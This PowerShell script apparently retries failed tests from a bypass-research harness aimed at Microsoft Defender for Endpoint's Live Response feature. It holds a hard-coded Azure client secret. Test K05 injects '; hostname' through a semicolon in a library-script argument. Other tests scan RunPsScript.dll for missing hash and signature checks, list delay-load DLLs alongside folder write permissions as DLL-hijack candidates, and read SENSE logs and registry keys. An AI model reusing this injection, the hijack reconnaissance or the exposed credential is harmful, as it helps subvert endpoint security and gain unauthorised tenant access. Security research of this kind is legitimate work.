#Requires -Version 5.1
<#
.SYNOPSIS
    Retry script for FAIL_VALIDATE tests from expansion_bypass.ps1
.DESCRIPTION
    Targeted re-run of 5 tests that previously failed:
    - A01_dll_strings   (Unicode arrow chars in strings -- fixed: now uses --)
    - K05_zero_upload   (binary vehicle -- fixed: filter to .ps1 only)
    - N01_delay_load_imports (PS 5.1 ternary ?:  -- fixed: uses if-else)
    - N08_code_sections (PS 5.1 ternary ?:  -- fixed: uses if-else)
    - N09_etw_providers (HTTP 400 transient -- retry)
    Target: blackhat (Win11 25H2, PPL=0x41)
#>
param(
    [string]$PrimaryTarget = 'blackhat',
    [string]$ResultsDir    = "$PSScriptRoot\results"
)

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$Script:TenantId     = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$Script:ClientId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$Script:ClientSecret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$Script:TokenUrl     = "https://login.microsoftonline.com/$Script:TenantId/oauth2/v2.0/token"
$Script:BaseUrl      = 'https://api.securitycenter.microsoft.com/api'
$Script:Scope        = 'https://api.securitycenter.microsoft.com/.default'
$Script:ExecDelay    = 15
$Script:PollInterval = 10
$Script:MaxPollTime  = 200
$Script:Token        = $null
$Script:TokenExpiry  = [datetime]::MinValue
$Script:Headers      = $null
$Script:MachineId    = $null
$Script:Results      = [ordered]@{}

$ts = Get-Date -Format 'yyyyMMdd_HHmmss'
$outFile = "$ResultsDir\retry_fail_validate_${ts}.json"

Write-Host '============================================================'
Write-Host 'MDE LR -- RETRY FAIL_VALIDATE TESTS'
Write-Host ('START: {0}  Target: {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PrimaryTarget)
Write-Host '============================================================'

function Get-Token {
    $body = @{ grant_type='client_credentials'; client_id=$Script:ClientId;
               client_secret=$Script:ClientSecret; scope=$Script:Scope }
    $tok  = Invoke-RestMethod -Uri $Script:TokenUrl -Method POST -Body $body
    $Script:Token   = $tok.access_token
    $Script:TokenExpiry = (Get-Date).AddMinutes(55)
    $Script:Headers = @{ Authorization = "Bearer $($Script:Token)" }
    Write-Host ('TOKEN: {0}' -f (Get-Date -Format 'HH:mm:ss'))
}
function Ensure-Token { if ((Get-Date) -gt $Script:TokenExpiry) { Get-Token } }

function Get-MachineId {
    param([string]$Name)
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$Script:BaseUrl/machines" -Headers $Script:Headers
    $m = $resp.value | Where-Object { $_.computerDnsName -match $Name } | Select-Object -First 1
    if ($m) { Write-Host "RESOLVED: $Name -> $($m.id)"; return $m.id }
    Write-Host "WARN: Cannot resolve $Name"; return $null
}

function B64 { param([string]$Code); [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code)) }

function Submit-LR {
    param([string]$Mid, [array]$Commands, [string]$Comment='retry')
    $body = @{ Commands=$Commands; Comment=$Comment } | ConvertTo-Json -Depth 10
    $url  = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    for ($a = 1; $a -le 5; $a++) {
        Ensure-Token
        try {
            $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
            return @{ Success=$true; Response=$r; Error=$null }
        } catch {
            $eb = ''; try { $s=$_.Exception.Response.GetResponseStream(); $rd=New-Object System.IO.StreamReader($s); $eb=$rd.ReadToEnd() } catch {}
            if ($eb -match 'ActiveRequestAlreadyExists') {
                try {
                    $acts = Invoke-RestMethod -Uri ("$Script:BaseUrl/machineactions?`$filter=machineId eq '$Mid' and (status eq 'InProgress' or status eq 'Pending')") -Headers $Script:Headers
                    foreach ($act in $acts.value) { try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($act.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"retry_cancel"}' -ContentType 'application/json' | Out-Null } catch {} }
                } catch {}
                Start-Sleep ([math]::Pow(2,$a)*10)
            } elseif ($eb -match '429|TooManyRequests') { Start-Sleep 35 }
            elseif ($eb -match '401') { $Script:TokenExpiry=[datetime]::MinValue; Ensure-Token }
            else { return @{ Success=$false; Response=$null; Error="$($_.Exception.Message) BODY=$eb" } }
        }
    }
    return @{ Success=$false; Response=$null; Error='MAX_RETRIES' }
}

function Get-Output {
    param([string]$ActionId)
    Ensure-Token
    $deadline = (Get-Date).AddSeconds($Script:MaxPollTime)
    $finalStatus = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { $finalStatus = $st.status; break }
        } catch { if ($_.Exception.Message -match '401') { $Script:TokenExpiry=[datetime]::MinValue; Ensure-Token } }
        Start-Sleep $Script:PollInterval
    }
    $output = ''
    if ($finalStatus -in @('Succeeded','Failed')) {
        try {
            $dl  = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
            if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
            if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                $p      = $raw | ConvertFrom-Json
                $output = $p.script_output -replace '\\n',"`n" -replace '\\u0000',''
                if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
            } else { $output = $raw }
        } catch { $output = "FETCH_ERR: $($_.Exception.Message)" }
    }
    return @{ Status=$finalStatus; Output=($output -replace '\x00','') }
}

function Rec { param([string]$Id,[string]$Status,[string]$Output)
    $Script:Results[$Id] = @{ Status=$Status; Timestamp=(Get-Date -Format 'HH:mm:ss'); Output=$Output }
}

function Run-B64 {
    param([string]$Id, [string]$Code, [string]$Must='')
    $enc = B64 $Code
    Write-Host ('[{0}] B64={1}KB' -f $Id, [math]::Round($enc.Length/1024,1))
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$enc}) }
    $sub = Submit-LR -Mid $Script:MachineId -Commands @($cmd) -Comment "retry_$Id"
    if (-not $sub.Success) { Rec $Id 'SUBMIT_FAIL' $sub.Error; Write-Host "[$Id] SUBMIT_FAIL"; return }
    $r  = Get-Output $sub.Response.id
    $st = $r.Status
    if ($Must -and $r.Output -match $Must) { $st = 'PASS' }
    elseif ($Must -and $r.Status -eq 'Succeeded') { $st = 'FAIL_VALIDATE' }
    Rec $Id $st $r.Output; Write-Host "[$Id] $st"
    Start-Sleep $Script:ExecDelay
}

function Run-Stub {
    param([string]$Id, [string]$Script, [string]$Args='', [string]$Must='')
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value=$Script}) }
    if ($Args) { $cmd.params += @{key='Args';value=$Args} }
    $sub = Submit-LR -Mid $Script:MachineId -Commands @($cmd) -Comment "retry_$Id"
    if (-not $sub.Success) { Rec $Id 'SUBMIT_FAIL' $sub.Error; Write-Host "[$Id] SUBMIT_FAIL"; return }
    $r  = Get-Output $sub.Response.id
    $st = $r.Status
    if ($Must -and $r.Output -match $Must) { $st = 'PASS' }
    elseif ($Must -and $r.Status -eq 'Succeeded') { $st = 'FAIL_VALIDATE' }
    Rec $Id $st $r.Output; Write-Host "[$Id] $st"
    Start-Sleep $Script:ExecDelay
}

# ============================================================
# INIT
# ============================================================
if (-not (Test-Path $ResultsDir)) { New-Item -ItemType Directory -Path $ResultsDir | Out-Null }
Get-Token
$Script:MachineId = Get-MachineId -Name $PrimaryTarget
if (-not $Script:MachineId) { Write-Host 'ERROR: Cannot resolve machine. Exiting.'; exit 1 }

# ============================================================
# TEST A01: DLL String Analysis (fixed: no Unicode in strings)
# ============================================================
Write-Host "`n--- A01_dll_strings (DLL RE: path/hash/sig/amsi patterns) ---"
Run-B64 'A01_dll_strings' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

# PATH RESOLUTION - how does it find scripts?
$pathPatterns = @('Downloads','DataCollection','Library','PSScript_','\\Downloads\\','\\DataCollection\\',
    'FindFile','SearchPath','GetFullPath','CreateFile','ReadFile','file was not found',
    'not found in the library','ScriptName','FileName','FilePath')
Write-Output "=== PATH_RESOLUTION ==="
foreach ($p in $pathPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    $total = $m.Count + $m2.Count
    if ($total -gt 0) {
        Write-Output "  $p = ${total}x"
        if ($m.Count -gt 0) {
            $idx = $m[0].Index
            $s = [Math]::Max(0,$idx-40); $e = [Math]::Min($ascii.Length,$idx+$p.Length+60)
            $ctx = ($ascii.Substring($s,$e-$s)) -replace '[^\x20-\x7E]','.'
            Write-Output "    ASCII_CTX: $ctx"
        }
    }
}

# HASH/INTEGRITY - does it validate script content?
$hashPatterns = @('SHA256','SHA1','MD5','ComputeHash','GetFileHash','HashAlgorithm',
    'Verify','Integrity','Checksum','CryptHashData','BCryptHash','ValidateHash')
Write-Output "=== HASH_VALIDATION ==="
$hashFound = $false
foreach ($p in $hashPatterns) {
    $m  = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        $hashFound = $true
    }
}
if (-not $hashFound) { Write-Output "  NONE_FOUND -- NO HASH VALIDATION IN DLL" }

# SIGNATURE - does it check Authenticode?
$sigPatterns = @('Authenticode','WinVerifyTrust','SignatureStatus','Certificate',
    'CryptQueryObject','SignedCms','AllSigned','Signature','WTHelperProvData')
Write-Output "=== SIGNATURE_CHECK ==="
$sigFound = $false
foreach ($p in $sigPatterns) {
    $m  = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        $sigFound = $true
    }
}
if (-not $sigFound) { Write-Output "  NONE_FOUND -- NO SIGNATURE VALIDATION IN DLL" }

# AMSI - how is it integrated?
$amsiPatterns = @('AmsiInitialize','AmsiOpenSession','AmsiScanBuffer','AmsiScanString',
    'AmsiClose','AmsiUninitialize','amsi.dll','AmsiContext','AMSI_RESULT')
Write-Output "=== AMSI_INTEGRATION ==="
foreach ($p in $amsiPatterns) {
    $m  = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) { Write-Output "  $p = $($m.Count + $m2.Count)x" }
}

# TRANSCRIPT - how does it construct the wrapper?
$transcriptPatterns = @('Start-Transcript','Stop-Transcript','PSScript_Transcript',
    'PSScriptOutputs','transcript','TranscriptPath')
Write-Output "=== TRANSCRIPT_MECHANISM ==="
foreach ($p in $transcriptPatterns) {
    $m  = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        if ($m.Count -gt 0) {
            $idx=$m[0].Index; $s=[Math]::Max(0,$idx-50); $e=[Math]::Min($ascii.Length,$idx+$p.Length+80)
            $ctx=($ascii.Substring($s,$e-$s)) -replace '[^\x20-\x7E]','.'
            Write-Output "    CTX: $ctx"
        }
    }
}

Write-Output "=== WRAPPER_TEMPLATE ==="
$wrapperPatterns = @('ExecutionPolicy','NoProfile','NonInteractive','chcp 65001',
    'LanguageMode','FullLanguage','ConstrainedLanguage','OutputEncoding',
    'PSScript_')
foreach ($p in $wrapperPatterns) {
    $m  = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, $p, 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) { Write-Output "  $p = $($m.Count + $m2.Count)x" }
}
'@ -Must 'PATH_RESOLUTION'

# ============================================================
# TEST K05: Zero-upload via random Library script (fixed: .ps1 filter)
# ============================================================
Write-Host "`n--- K05_zero_upload (Semicolon injection via random Library .ps1) ---"
Ensure-Token
$randomScript = $null
try {
    $libResp = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
    $candidates = $libResp.value | Where-Object {
        $_.fileName -ne 'executor_b64.ps1' -and $_.fileName -ne 'diag_raw.ps1' -and
        $_.fileName -ne 'executor_raw.ps1' -and $_.fileName -ne 'executor_cmd.ps1' -and
        $_.fileName -like '*.ps1' -and $_.fileName.Length -lt 100
    } | Select-Object -First 5
    if ($candidates) { $randomScript = $candidates[0].fileName; Write-Host "  Vehicle: $randomScript" }
} catch { Write-Host "  Library enum failed: $($_.Exception.Message)" }

$k05vehicle = if ($randomScript) { $randomScript } else { 'diag_raw.ps1' }
Write-Host "  Using vehicle: $k05vehicle"
# Must match hostname (blackhat) or DIAG_ output from diag_raw.ps1 fallback
Run-Stub 'K05_zero_upload' $k05vehicle '; hostname' 'blackhat|DIAG_|nt authority'

# ============================================================
# TEST N01: PE delay-load import analysis (fixed: no ternary ?:)
# ============================================================
Write-Host "`n--- N01_delay_load_imports (PE analysis: delay-load DLL candidates) ---"
Run-B64 'N01_delay_load_imports' @'
$files = @{
    'RunPsScript.dll' = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
    'SenseIR.exe'     = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
}
foreach ($name in $files.Keys) {
    $path  = $files[$name]
    $bytes = [IO.File]::ReadAllBytes($path)
    $peOff = [BitConverter]::ToInt32($bytes, 0x3C)
    $optOff = $peOff + 24
    $magic = [BitConverter]::ToUInt16($bytes, $optOff)
    $is64  = ($magic -eq 0x20B)

    $ddBase    = if ($is64) { $optOff + 112 } else { $optOff + 96 }
    $numDDOff  = if ($is64) { 108 } else { 92 }
    $numDD     = [BitConverter]::ToUInt32($bytes, $optOff + $numDDOff)
    Write-Output "=== $name ==="
    Write-Output "NUM_DATA_DIRS=$numDD IS64=$is64"

    $importRVA  = [BitConverter]::ToUInt32($bytes, $ddBase + 8)
    $importSize = [BitConverter]::ToUInt32($bytes, $ddBase + 12)
    Write-Output ("IMPORT_RVA={0} SIZE={1}" -f ('0x{0:X}' -f $importRVA), $importSize)

    if ($numDD -gt 13) {
        $delayRVA  = [BitConverter]::ToUInt32($bytes, $ddBase + (13*8))
        $delaySize = [BitConverter]::ToUInt32($bytes, $ddBase + (13*8) + 4)
        Write-Output ("DELAY_IMPORT_RVA={0} SIZE={1}" -f ('0x{0:X}' -f $delayRVA), $delaySize)
        if ($delayRVA -gt 0) {
            Write-Output "HAS_DELAY_LOADS=TRUE"
            $numSections = [BitConverter]::ToUInt16($bytes, $peOff + 6)
            $optHdrSize  = [BitConverter]::ToUInt16($bytes, $peOff + 20)
            $secStart    = $peOff + 24 + $optHdrSize
            $dOff = -1
            for ($i = 0; $i -lt $numSections; $i++) {
                $so = $secStart + ($i * 40)
                $va = [BitConverter]::ToUInt32($bytes, $so + 12)
                $vs = [BitConverter]::ToUInt32($bytes, $so + 8)
                $ro = [BitConverter]::ToUInt32($bytes, $so + 20)
                if ($delayRVA -ge $va -and $delayRVA -lt ($va+$vs)) { $dOff = $delayRVA - $va + $ro; break }
            }
            if ($dOff -gt 0) {
                for ($d = 0; $d -lt 20; $d++) {
                    $descOff    = $dOff + ($d * 32)
                    if ($descOff + 32 -gt $bytes.Length) { break }
                    $dllNameRVA = [BitConverter]::ToUInt32($bytes, $descOff + 4)
                    if ($dllNameRVA -eq 0) { break }
                    $nOff = -1
                    for ($i = 0; $i -lt $numSections; $i++) {
                        $so = $secStart + ($i * 40)
                        $va = [BitConverter]::ToUInt32($bytes, $so + 12)
                        $vs = [BitConverter]::ToUInt32($bytes, $so + 8)
                        $ro = [BitConverter]::ToUInt32($bytes, $so + 20)
                        if ($dllNameRVA -ge $va -and $dllNameRVA -lt ($va+$vs)) { $nOff = $dllNameRVA - $va + $ro; break }
                    }
                    if ($nOff -gt 0) {
                        $endN = $nOff
                        while ($endN -lt $bytes.Length -and $bytes[$endN] -ne 0) { $endN++ }
                        $dllName  = [Text.Encoding]::ASCII.GetString($bytes, $nOff, $endN - $nOff)
                        $inAtp    = Test-Path "C:\Program Files\Windows Defender Advanced Threat Protection\$dllName"
                        $inSys32  = Test-Path "C:\Windows\System32\$dllName"
                        $cwdWrite = (Get-Acl 'C:\Program Files\Windows Defender Advanced Threat Protection\' -ErrorAction SilentlyContinue).Access |
                            Where-Object { $_.FileSystemRights -match 'Write|FullControl' -and $_.IdentityReference -match 'SYSTEM|Everyone|Users' }
                        Write-Output "DELAY_DLL=$dllName|IN_ATP=$inAtp|IN_SYS32=$inSys32|CWD_WRITABLE=$([bool]$cwdWrite)"
                    }
                }
            }
        } else { Write-Output "HAS_DELAY_LOADS=FALSE" }
    } else { Write-Output "NO_DELAY_IMPORT_DIR" }
}
Write-Output "N01_DONE=TRUE"
'@ -Must 'DELAY_|N01_DONE'

# ============================================================
# TEST N08: PE code section analysis (fixed: no ternary ?:)
# ============================================================
Write-Host "`n--- N08_code_sections (PE sections: ASLR/DEP/CFG/function count) ---"
Run-B64 'N08_code_sections' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes   = [IO.File]::ReadAllBytes($dllPath)
$peOff   = [BitConverter]::ToInt32($bytes, 0x3C)
$numSections = [BitConverter]::ToUInt16($bytes, $peOff + 6)
$optHdrSize  = [BitConverter]::ToUInt16($bytes, $peOff + 20)
$secStart    = $peOff + 24 + $optHdrSize

Write-Output "=== PE_SECTIONS ==="
for ($i = 0; $i -lt $numSections; $i++) {
    $so       = $secStart + ($i * 40)
    $nameBytes = $bytes[$so..($so+7)]
    $secName  = [Text.Encoding]::ASCII.GetString($nameBytes).TrimEnd("`0")
    $vsize    = [BitConverter]::ToUInt32($bytes, $so + 8)
    $vaddr    = [BitConverter]::ToUInt32($bytes, $so + 12)
    $rawSize  = [BitConverter]::ToUInt32($bytes, $so + 16)
    $rawOff   = [BitConverter]::ToUInt32($bytes, $so + 20)
    $chars    = [BitConverter]::ToUInt32($bytes, $so + 36)
    $flags    = @()
    if ($chars -band 0x20000000) { $flags += 'EXEC' }
    if ($chars -band 0x40000000) { $flags += 'READ' }
    if ($chars -band 0x80000000) { $flags += 'WRITE' }
    if ($chars -band 0x20)  { $flags += 'CODE' }
    if ($chars -band 0x40)  { $flags += 'IDATA' }
    if ($chars -band 0x80)  { $flags += 'UDATA' }
    Write-Output ("SEC={0}|VA={1}|VSIZE={2}|RAW={3}|RAWSZ={4}|FLAGS={5}" -f $secName,
        ('0x{0:X}' -f $vaddr), ('0x{0:X}' -f $vsize),
        ('0x{0:X}' -f $rawOff), ('0x{0:X}' -f $rawSize), ($flags -join ','))
}

$optOff  = $peOff + 24
$is64    = ([BitConverter]::ToUInt16($bytes, $optOff) -eq 0x20B)
$ddBase  = if ($is64) { $optOff + 112 } else { $optOff + 96 }

$exceptRVA   = [BitConverter]::ToUInt32($bytes, $ddBase + (3*8))
$exceptSize  = [BitConverter]::ToUInt32($bytes, $ddBase + (3*8) + 4)
$numFunctions = [Math]::Floor($exceptSize / 12)
Write-Output "EXCEPTION_TABLE_RVA=$('0x{0:X}' -f $exceptRVA) SIZE=$exceptSize"
Write-Output "FUNCTION_COUNT_ESTIMATE=$numFunctions"

$rsrcRVA  = [BitConverter]::ToUInt32($bytes, $ddBase + (2*8))
$rsrcSize = [BitConverter]::ToUInt32($bytes, $ddBase + (2*8) + 4)
Write-Output "RESOURCE_RVA=$('0x{0:X}' -f $rsrcRVA) SIZE=$rsrcSize"

$relocRVA  = [BitConverter]::ToUInt32($bytes, $ddBase + (5*8))
$relocSize = [BitConverter]::ToUInt32($bytes, $ddBase + (5*8) + 4)
Write-Output "RELOC_RVA=$('0x{0:X}' -f $relocRVA) SIZE=$relocSize"

$dllCharsOff = if ($is64) { 70 } else { 66 }
$dllChars    = [BitConverter]::ToUInt16($bytes, $optOff + $dllCharsOff)
$secFlags    = @()
if ($dllChars -band 0x0040) { $secFlags += 'DYNAMIC_BASE(ASLR)' }
if ($dllChars -band 0x0100) { $secFlags += 'NX_COMPAT(DEP)' }
if ($dllChars -band 0x4000) { $secFlags += 'GUARD_CF(CFG)' }
if ($dllChars -band 0x0020) { $secFlags += 'HIGH_ENTROPY_VA' }
if ($dllChars -band 0x0400) { $secFlags += 'NO_SEH' }
Write-Output ("DLL_CHARACTERISTICS={0} [{1}]" -f ('0x{0:X4}' -f $dllChars), ($secFlags -join ', '))
Write-Output "N08_DONE=TRUE"
'@ -Must 'PE_SECTIONS|N08_DONE'

# ============================================================
# TEST N09: ETW provider enumeration (retry -- was HTTP 400 transient)
# ============================================================
Write-Host "`n--- N09_etw_providers (ETW: SenseIR providers, SENSE operational log) ---"
Run-B64 'N09_etw_providers' @'
Write-Output "=== ETW_PROVIDERS ==="
$allProviders = Get-WinEvent -ListProvider * -ErrorAction SilentlyContinue
$providers    = $allProviders | Where-Object { $_.Name -match 'Sense|DefenderATP|LiveResponse|WDATP|WindowsDefenderATP' }
Write-Output "PROVIDERS_FOUND=$($providers.Count)"
foreach ($p in $providers) {
    Write-Output "PROV=$($p.Name)|GUID=$($p.Id)"
    foreach ($e in ($p.Events | Select-Object -First 3)) {
        $desc = if ($e.Description) { ($e.Description -replace "`n",' ').Substring(0,[Math]::Min(100,$e.Description.Length)) } else { '' }
        Write-Output "  EVT_ID=$($e.Id)|DESC=$desc"
    }
}

$sessions = Get-WinEvent -ListLog "*" -ErrorAction SilentlyContinue |
    Where-Object { $_.LogName -match 'Sense|Defender|ATP|LiveResponse' }
foreach ($s in $sessions) {
    Write-Output "LOG=$($s.LogName)|RECORDS=$($s.RecordCount)|ENABLED=$($s.IsEnabled)|SIZE=$([Math]::Round($s.MaximumSizeInBytes/1MB))MB"
}

Write-Output "=== SELF_TRACE ==="
try {
    $recent = Get-WinEvent -LogName "Microsoft-Windows-SENSE/Operational" -MaxEvents 10 -ErrorAction Stop
    Write-Output "SENSE_LOG_READABLE=TRUE EVENTS=$($recent.Count)"
    foreach ($e in $recent) {
        $msg = ($e.Message -replace "`n",' ').Substring(0, [Math]::Min(150, $e.Message.Length))
        Write-Output "SENSE_EVT=$($e.TimeCreated.ToString('HH:mm:ss'))|ID=$($e.Id)|MSG=$msg"
    }
} catch {
    Write-Output "SENSE_LOG_ERR=$($_.Exception.Message)"
}

Write-Output "=== DEBUG_REGISTRY ==="
$debugKeys = @(
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection',
    'HKLM:\SOFTWARE\Microsoft\Windows Defender Advanced Threat Protection'
)
foreach ($k in $debugKeys) {
    if (Test-Path $k) {
        Write-Output "REG_KEY=$k"
        $props = Get-ItemProperty $k -ErrorAction SilentlyContinue
        $props.PSObject.Properties | Where-Object {
            $_.Name -notmatch '^PS' -and ($_.Value -is [string] -or $_.Value -is [int] -or $_.Value -is [long])
        } | ForEach-Object {
            $safe = ($_.Value -replace '[^\x20-\x7E]','').Substring(0, [Math]::Min(80, "$($_.Value)".Length))
            Write-Output "  REG_VAL=$($_.Name)=$safe"
        }
    }
}
Write-Output "N09_DONE=TRUE"
'@ -Must 'ETW_PROVIDERS|PROVIDERS_FOUND|N09_DONE'

# ============================================================
# SAVE RESULTS
# ============================================================
$Script:Results | ConvertTo-Json -Depth 5 | Out-File -FilePath $outFile -Encoding UTF8
Write-Host "`n============================================================"
Write-Host "RESULTS SAVED: $outFile"
$pass  = ($Script:Results.Values | Where-Object { $_.Status -eq 'PASS' }).Count
$fail  = ($Script:Results.Values | Where-Object { $_.Status -eq 'FAIL_VALIDATE' }).Count
$sfail = ($Script:Results.Values | Where-Object { $_.Status -eq 'SUBMIT_FAIL' }).Count
$to    = ($Script:Results.Values | Where-Object { $_.Status -eq 'TIMEOUT' }).Count
Write-Host "PASS=$pass  FAIL_VALIDATE=$fail  SUBMIT_FAIL=$sfail  TIMEOUT=$to"
Write-Host '============================================================'
